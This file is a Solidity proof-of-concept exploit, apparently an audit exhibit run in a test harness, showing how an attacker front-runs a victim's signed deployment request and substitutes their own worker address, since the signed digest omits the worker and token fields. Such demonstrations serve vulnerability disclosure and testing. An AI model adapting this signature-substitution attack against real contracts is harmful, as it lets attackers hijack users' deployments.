// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";
import "../MockERC721.sol";

contract Exploit_225_L10_r1 is ExhibitHarness {
    MockERC721 nft;
    address victim;
    address attacker;
    address attackerWorker;
    bytes32 projId;
    string constant PROPOSAL = "base64ProposalData";
    string constant SERVER_URL = "app.crestal.network";

    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_victim_signature", 1);
        _impact("cond_front_run", 1);

        victim = vm.addr(0xA11CE);
        attacker = address(0xBEEF);
        attackerWorker = address(0xCAFE);
        _attacker(attacker);
        _victim(victim);

        // Setup: NFT contract and mint tokenId 1 to victim
        nft = new MockERC721();
        blueprint.setNFTContractAddress(address(nft));
        nft.mint(victim, 1);

        projId = keccak256("victimProject");

        // Victim signs digest (does NOT cover tokenId or privateWorkerAddress)
        bytes32 digest = blueprint.getRequestDeploymentDigest(projId, PROPOSAL, SERVER_URL);
        (uint8 v, bytes32 r, bytes32 s) = vm.sign(0xA11CE, digest);
        bytes memory sig = abi.encodePacked(r, s, v);

        // Attacker submits with substituted privateWorkerAddress
        bytes memory data = abi.encodeWithSelector(
            blueprint.createAgentWithSigWithNFT.selector,
            projId, PROPOSAL, attackerWorker, SERVER_URL, sig, 1
        );
        bool ok = _bypass("substitutedWorkerInSig", address(blueprint), data);
        assertTrue(ok, "bypass failed");

        // Forbidden effect: attacker's worker assigned to victim's deployment
        bytes32 requestID = blueprint.getLatestDeploymentRequestID(victim);
        (, address assignedWorker) = blueprint.requestDeploymentStatus(requestID);
        assertEq(assignedWorker, attackerWorker, "worker not attacker");
    }
}
